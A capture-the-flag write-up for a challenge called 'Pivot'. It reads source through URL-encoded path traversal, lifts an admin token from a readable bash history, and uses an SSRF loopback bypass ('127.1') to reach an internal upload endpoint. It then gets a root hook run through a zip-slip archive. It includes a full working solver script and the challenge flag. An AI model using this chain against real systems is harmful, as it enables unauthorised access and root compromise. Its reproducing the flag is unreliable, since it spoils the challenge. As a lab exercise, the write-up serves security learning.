# Pivot — Misc (id 98)

> You said you can hack into any system, right?
> Prove it.
>
> **Author:** t4k1

The challenge is tagged `misc`, of type `docker`, with the tags `zip-slip`, `path-traversal` and `ssrf`. We connect over TLS to a service that is nothing more than a small text menu:

```text
+-------------+
|  P I V O T  |
+-------------+

commands:
  read <path>    read a file from files/
  fetch <url>    fetch a url
  exit
```

Only two features, so two leads to chase. We'll quickly see that they combine with a backup loop running as root in the background.

## The `read` filter and its unfortunate ordering

First attempts to probe the `read` command:

```text
> read /etc/passwd
[-] absolute paths are not allowed
> read ../etc/passwd
[*] reading files/etc/passwd
[-] not found
```

Absolute paths are rejected, and `../` disappears from the path — the `files/etc/passwd` message shows the string was stripped. At first glance you might think path traversal is blocked. By managing to read the application source through an encoded variant, we understand why that conclusion was premature:

```python
path = unquote(path.replace("../", ""))
with open("/opt/app/files/" + path, "rb") as f:
    ...
```

The `replace("../", "")` runs **before** `unquote()`. Anything we send URL-encoded therefore bypasses the filter and gets decoded right before the file is opened. We just need to send `..%2f` (or `%2e%2e%2f`):

```text
> read ..%2f..%2f..%2fetc%2fpasswd
[*] reading files/../../../etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
...
app:x:1002:1002::/opt/app:/usr/sbin/nologin
```

The working directory is `/opt/app` and the prefix used is `/opt/app/files/`. Three `../../../` climbs are enough to get back to `/` and read any file accessible to the process.

## Reading the app code and the container startup

To find out which program is running, we read `/proc/self/cmdline` through the same path:

```text
> read ..%2f..%2f..%2fproc%2fself%2fcmdline
[*] reading files/../../../proc/self/cmdline
python3 /opt/app/app.py
```

Then `/opt/app/app.py`, which notably contains:

```python
BASE = "/opt/app/files/"
...
def do_read(path):
    if path.startswith("/"):
        say("[-] absolute paths are not allowed")
        return
    path = unquote(path.replace("../", ""))
    ...
```

The same file reveals `do_fetch()`:

```python
host = urlsplit(url).hostname or ""
if host in ("localhost", "127.0.0.1"):
    say("[-] blocked: no localhost allowed")
    return
p = subprocess.run(["curl", "-sSi", "--max-time", "2",
                    "--proto", "=http,gopher", "--url", url], ...)
```

So the SSRF is "protected" only by a blacklist of two exact strings. We keep that in mind and look at what the startup script says; it's world-readable in `/entrypoint.sh`:

```text
> read ..%2f..%2f..%2fentrypoint.sh
```

```sh
TOKEN=$(od -An -N16 -tx1 /dev/urandom | tr -d ' \n')
PORT=$((8000 + $(od -An -N2 -tu2 /dev/urandom | tr -d ' ') % 1000))

mkdir -p /var/lib/backup/inbox
chmod 1733 /var/lib/backup/inbox
...
cat > /home/sysadmin/.bash_history <<HIST
ls
cd /opt/admin
export ADMIN_TOKEN=$TOKEN
uvicorn admin:app --host 127.0.0.1 --port \$((8000 + RANDOM % 1000)) &
...
HIST
chmod 644 /home/sysadmin/.bash_history
...
env -i PATH=/usr/bin:/bin HOME=/home/sysadmin ADMIN_TOKEN=$TOKEN \
    setpriv --reuid=sysadmin --regid=sysadmin --init-groups \
    python3 -m uvicorn admin:app --app-dir /opt/admin --host 127.0.0.1 --port $PORT --log-level critical &
(while true; do python3 /opt/backup/restore.py || true; sleep 15; done) &
```

Three key facts emerge. First, an admin panel listens only on `127.0.0.1`, on a random port between 8000 and 8999, as user `sysadmin` (uid 1001). Second, its token is written into `/home/sysadmin/.bash_history`, whose permissions are `644`, so user `app` can read it. Third, a loop running as **root** executes `/opt/backup/restore.py` every 15 seconds.

We read the history to get the token:

```text
> read ..%2f..%2f..%2fhome%2fsysadmin%2f.bash_history
...
export ADMIN_TOKEN=...
```

And we find the actual listening port in `/proc/net/tcp`:

```text
> read ..%2f..%2f..%2fproc%2fnet%2ftcp
...
1: 0100007F:2028 00000000:0000 0A ... uid 1001
```

The line in state `0A` (LISTEN) on `0100007F` corresponds to `127.0.0.1` in little-endian. Port `2028` in hex is `8232` in decimal. It changes on every instance — on another instance we saw `0x1f4a`, i.e. 8010. We could also confirm via `/proc/<pid>/cmdline`, where `--port 8232` appears.

## Bypassing the SSRF blacklist

The filter compares the hostname against `localhost` or `127.0.0.1`. But `curl` accepts several spellings of the loopback address that don't match those strings: `127.1` (short form), `0x7f000001`, or `2130706433` (decimal integer). All of them point to `127.0.0.1` while slipping past the filter.

```text
> fetch http://127.1:8232/
[*] fetching http://127.1:8232/
HTTP/1.1 200 OK
server: uvicorn
content-type: application/json

{"service":"admin panel"}
```

We then retrieve the OpenAPI specification:

```text
> fetch http://127.1:8232/openapi.json
```

The application is a FastAPI service with:

- `GET /` → `{"service":"admin panel"}`
- `GET /health`
- `GET /upload?token=<ADMIN_TOKEN>&name=<nom>&data=<base64>`

The `token` parameter is mandatory, and `data` must be valid base64. We check it easily:

```text
> fetch http://127.1:8232/upload?token=wrong&name=x&data=aGVsbG8=
HTTP/1.1 403 Forbidden
{"detail":"bad token"}

> fetch http://127.1:8232/upload?token=<ADMIN_TOKEN>&name=x&data=aGVsbG8=
HTTP/1.1 400 Bad Request
{"detail":"data must be base64"}
```

The `data must be base64` message is a bit surprising for `aGVsbG8=` which is valid base64; the endpoint probably expects an archive or a more specific format, which the restore script confirms.

## Zip-slip and a hook executed as root

We read `/opt/backup/restore.py` through the path traversal:

```python
INBOX = "/var/lib/backup/inbox"
RESTORE = "/var/lib/backup/restore"
HOOKS = "/var/lib/backup/hooks"

for name in sorted(os.listdir(INBOX)):
    path = os.path.join(INBOX, name)
    try:
        with zipfile.ZipFile(path) as z:
            for entry in z.namelist():
                if entry.endswith("/"):
                    continue
                dest = os.path.join(RESTORE, entry)
                os.makedirs(os.path.dirname(dest), exist_ok=True)
                with open(dest, "wb") as f:
                    f.write(z.read(entry))
    except (zipfile.BadZipFile, OSError):
        pass
    os.remove(path)

for hook in sorted(os.listdir(HOOKS)):
    path = os.path.join(HOOKS, hook)
    if hook.endswith(".sh"):
        subprocess.run(["sh", path], ...)
```

Two weaknesses chain together perfectly. On one hand, `os.path.join(RESTORE, entry)` isn't normalized: a ZIP entry named `../hooks/pwn.sh` is extracted to `/var/lib/backup/restore/../hooks/pwn.sh`, i.e. `/var/lib/backup/hooks/pwn.sh`. Classic zip-slip. On the other hand, right after extraction, the script executes every `.sh` file in `/var/lib/backup/hooks` as root.

Exploitation therefore consists of building a ZIP containing a script that copies the root flag to a file readable by user `app`:

```python
hook = """#!/bin/sh
cp /root/flag.txt /opt/app/files/agent_g_flag.txt 2>/dev/null
chmod 644 /opt/app/files/agent_g_flag.txt 2>/dev/null
"""

zbuf = io.BytesIO()
with zipfile.ZipFile(zbuf, "w") as z:
    z.writestr("../hooks/agent_g_pwn.sh", hook)
zip_b64 = base64.b64encode(zbuf.getvalue()).decode()
```

We send the archive through the admin panel, itself reached via the SSRF:

```python
params = urllib.parse.urlencode({
    "token": ADMIN_TOKEN,
    "name": "agent_g.zip",
    "data": zip_b64,
})
c.cmd("fetch http://127.1:%d/upload?%s" % (admin_port, params))
```

The response confirms it was saved:

```json
{"saved":"agent_g.zip","note":"restored on the next backup run"}
```

All that's left is to wait at most 15 seconds for the root loop to run `restore.py` and execute the hook. We then read the copied file:

```text
> read ..%2f..%2f..%2fopt%2fapp%2ffiles%2fagent_g_flag.txt

== /root/flag.txt
shellmates{r34d_f3tch_p1v0t_z1p_sl1p_r00t}
```

## The full script

The solver automates the whole chain: TLS connection, token recovery from the history, admin port lookup in `/proc/net/tcp`, zip-slip archive creation, upload through the SSRF, and periodic polling of the exfiltrated file.

```python
#!/usr/bin/env python3
"""
Pivot (misc, id 98) — solveur automatique.

Enchaînement :
  1. Path traversal dans `read` : le filtre fait `path.replace("../", "")` PUIS
     `unquote(path)`. On envoie ..%2f..%2f..%2f... -> après remplacement il ne
     reste rien à supprimer, puis unquote transforme %2f en /, d'où une remontée
     de /opt/app/files/ vers /.
  2. On lit /home/sysadmin/.bash_history (644) qui contient ADMIN_TOKEN=...
  3. On lit /proc/net/tcp pour trouver le port d'écoute 127.0.0.1 de l'admin
     (uvicorn, uid 1001), par ex. 0x2028 = 8232.
  4. SSRF dans `fetch` : le filtre n'interdit que les hôtes "localhost" et
     "127.0.0.1". `127.1` (ou 0x7f000001, 2130706433) pointe pourtant sur
     loopback et passe.
  5. On POST (via GET curl) /upload?token=...&name=...&data=<zip b64> sur
     l'admin. Le ZIP contient une entrée `../hooks/pwn.sh` : zip-slip qui écrit
     dans /var/lib/backup/hooks. restore.py, lancé en root toutes les 15 s,
     extrait l'archive puis exécute les .sh du dossier hooks en root.
  6. Le hook copie /root/flag.txt vers /opt/app/files/<fichier lisible> et le
     script le relit via le path traversal.

Usage :
  python3 solve.py <host>          (host fourni par docker_status, port TLS 443)
  HOST=... python3 solve.py
"""
import base64
import io
import os
import random
import re
import socket
import ssl
import string
import sys
import time
import urllib.parse
import zipfile

HOST = sys.argv[1] if len(sys.argv) > 1 else os.environ.get("HOST", "")
if not HOST:
    raise SystemExit("Usage: solve.py <host>  (ou HOST=... solve.py)")

PORT = 443


class PivotClient:
    def __init__(self, host, port=443):
        ctx = ssl.create_default_context()
        self.sock = ctx.wrap_socket(socket.create_connection((host, port), timeout=15), server_hostname=host)
        self.sock.settimeout(0.5)
        self.buf = b""
        self._read_until(b"> ")

    def _read_until(self, marker=b"> "):
        while not self.buf.endswith(marker):
            try:
                chunk = self.sock.recv(65536)
                if not chunk:
                    break
                self.buf += chunk
            except socket.timeout:
                if self.buf.endswith(marker):
                    break
                # si le prompt n'arrive pas, on rend ce qu'on a au bout de quelques essais
                if len(self.buf) > 0 and not marker:
                    break
                continue
        data, self.buf = self.buf, b""
        return data

    def cmd(self, line):
        self.sock.sendall((line + "\n").encode())
        time.sleep(0.05)
        return self._read_until(b"> ").decode(errors="replace")

    def read(self, rel_to_files):
        return self.cmd("read " + rel_to_files)

    def close(self):
        self.sock.close()


TRAV = "..%2f" * 3  # /opt/app/files/ + ../../../ = /


def main():
    print("[*] Connexion à", HOST)
    c = PivotClient(HOST, PORT)

    # 1. Token admin dans l'historique bash
    hist = c.read(TRAV + "home%2fsysadmin%2f.bash_history")
    m = re.search(r"ADMIN_TOKEN=([0-9a-fA-F]+)", hist)
    if not m:
        print(hist)
        raise SystemExit("ADMIN_TOKEN introuvable")
    token = m.group(1)
    print("[+] ADMIN_TOKEN =", token)

    # 2. Port interne de l'admin panel via /proc/net/tcp
    tcp = c.read(TRAV + "proc%2fnet%2ftcp")
    ports = []
    for line in tcp.splitlines():
        parts = line.split()
        if len(parts) > 3 and parts[3] == "0A":  # LISTEN
            local = parts[1]  # ex: 0100007F:2028
            if ":" in local:
                ip_hex, port_hex = local.split(":")
                port = int(port_hex, 16)
                if ip_hex == "0100007F" and port != 1337:
                    ports.append(port)
    if not ports:
        print(tcp)
        raise SystemExit("Port admin introuvable")
    admin_port = ports[0]
    print("[+] admin panel sur 127.0.0.1:%d (port hex %04x)" % (admin_port, admin_port))

    # 3. ZIP zip-slip -> /var/lib/backup/hooks/*.sh exécuté en root
    suffix = "".join(random.choices(string.ascii_lowercase + string.digits, k=8))
    out_name = f"agent_g_flag_{suffix}.txt"
    hook = f"""#!/bin/sh
cp /root/flag.txt /opt/app/files/{out_name} 2>/dev/null
chmod 644 /opt/app/files/{out_name} 2>/dev/null
"""
    zbuf = io.BytesIO()
    with zipfile.ZipFile(zbuf, "w", compression=zipfile.ZIP_DEFLATED) as z:
        z.writestr("../hooks/agent_g_pwn.sh", hook)
    zip_b64 = base64.b64encode(zbuf.getvalue()).decode()

    params = urllib.parse.urlencode({
        "token": token,
        "name": f"agent_g_{suffix}.zip",
        "data": zip_b64,
    })
    url = f"http://127.1:{admin_port}/upload?{params}"
    resp = c.cmd("fetch " + url)
    print("[*] Upload via SSRF :", resp.strip().splitlines()[-1][:200])
    time.sleep(1)

    # 4. Attente du passage de restore.py (toutes les 15 s) puis lecture
    flag = None
    for i in range(25):
        content = c.read(TRAV + "opt%2fapp%2ffiles%2f" + out_name)
        m = re.search(r"shellmates\{[^}]+\}", content)
        if m:
            flag = m.group(0)
            break
        if "not found" not in content and "reading files" in content:
            # contenu inattendu mais peut-être encore en cours
            pass
        time.sleep(1.5)

    c.close()
    if flag:
        print("\nFLAG:", flag)
    else:
        raise SystemExit("[-] Le hook n'a pas encore produit le flag (relancer).")


if __name__ == "__main__":
    main()
```

Usage:

```bash
python3 challenges/misc/pivot/solve.py <instance_host>
```

## The flag

```text
shellmates{r34d_f3tch_p1v0t_z1p_sl1p_r00t}
```
